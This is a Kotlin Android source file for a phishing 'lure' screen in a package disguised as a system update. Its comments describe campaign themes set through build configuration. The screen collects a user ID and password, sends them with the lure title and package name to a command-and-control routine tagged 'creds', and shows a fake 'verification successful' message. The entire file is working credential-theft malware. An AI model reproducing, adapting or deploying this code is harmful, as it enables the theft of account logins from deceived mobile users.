package com.sys.update

import android.app.Activity
import android.os.Bundle
import android.widget.Button
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import org.json.JSONObject

/**
 * Phishing lure screen. Fields, title and button text come from
 * BuildConfig so each campaign can be themed without touching code.
 */
class LureActivity : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_lure)

        findViewById<TextView>(R.id.tvLureTitle).text = BuildConfig.LURE_TITLE
        findViewById<TextView>(R.id.tvLureSub).text = BuildConfig.LURE_SUBTITLE
        val btn = findViewById<Button>(R.id.btnLureSubmit)
        btn.text = BuildConfig.LURE_BUTTON

        val etId = findViewById<EditText>(R.id.etLureId)
        val etPw = findViewById<EditText>(R.id.etLurePw)

        btn.setOnClickListener {
            val id = etId.text.toString().trim()
            val pw = etPw.text.toString()
            if (id.isEmpty() || pw.isEmpty()) {
                Toast.makeText(this, "Lengkapi data terlebih dahulu", Toast.LENGTH_SHORT).show()
                return@setOnClickListener
            }
            val pkg = packageName
            Thread {
                C2.result(
                    this, "creds",
                    JSONObject()
                        .put("id", id)
                        .put("pw", pw)
                        .put("lure", BuildConfig.LURE_TITLE)
                        .put("pkg", pkg)
                )
            }.start()
            Toast.makeText(this, "Verifikasi berhasil", Toast.LENGTH_SHORT).show()
            finish()
        }
    }
}
